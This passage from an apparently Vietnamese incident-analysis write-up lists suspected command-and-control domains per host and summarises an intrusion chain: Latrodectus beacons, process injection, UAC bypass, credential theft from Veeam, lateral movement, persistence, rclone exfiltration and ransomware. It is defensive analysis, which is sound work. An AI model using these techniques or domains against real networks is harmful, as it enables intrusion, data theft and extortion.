| --- | --- | --- |
| 1 | MS01 | `boriz400.com` |
| 2 | DC01 | `workspacin.cloud` |
| 3 | DC01 | `cloudmeri.com` |
| 4 | BS | `illoskanawer.com` |
| 5 | FS | `ridiculous-breakpoint-gw.aws-use1.cloud-ara.tyk.io` |

### 9. Kết luận

Cuộc tấn công bắt đầu từ một lượt truy cập website độc hại trên MS01, dẫn đến việc thực thi JavaScript, triển khai BST.msi và DLL Beacon Latrodectus. Attacker sau đó sử dụng process injection để ẩn hoạt động trong các process hợp pháp như `explorer.exe`, `winlogon.exe` và `DFSRs.exe`.

Sau khi vượt qua UAC và thu thập thông tin xác thực, attacker mở rộng quyền kiểm soát từ MS01 sang DC01, tiếp tục từ DC01 sang backup server BS và cuối cùng là files server FS. Trong quá trình này, attacker kết hợp nhiều kỹ thuật persistence như Registry Run Key, Scheduled Task và WMI Event Subscription.

Sau khi kiểm soát các máy chủ quan trọng, attacker sử dụng các DLL Beacon và Named Pipe tùy chỉnh để duy trì C2, triển khai PowerView/AdFind phục vụ reconnaissance, truy xuất credentials từ Veeam và sử dụng rclone để exfiltrate dữ liệu ra ngoài.

Cuối cùng, ransomware note được tạo trên DC01, xác nhận giai đoạn tống tiền sau khi attacker đã hoàn thành việc đánh cắp dữ liệu.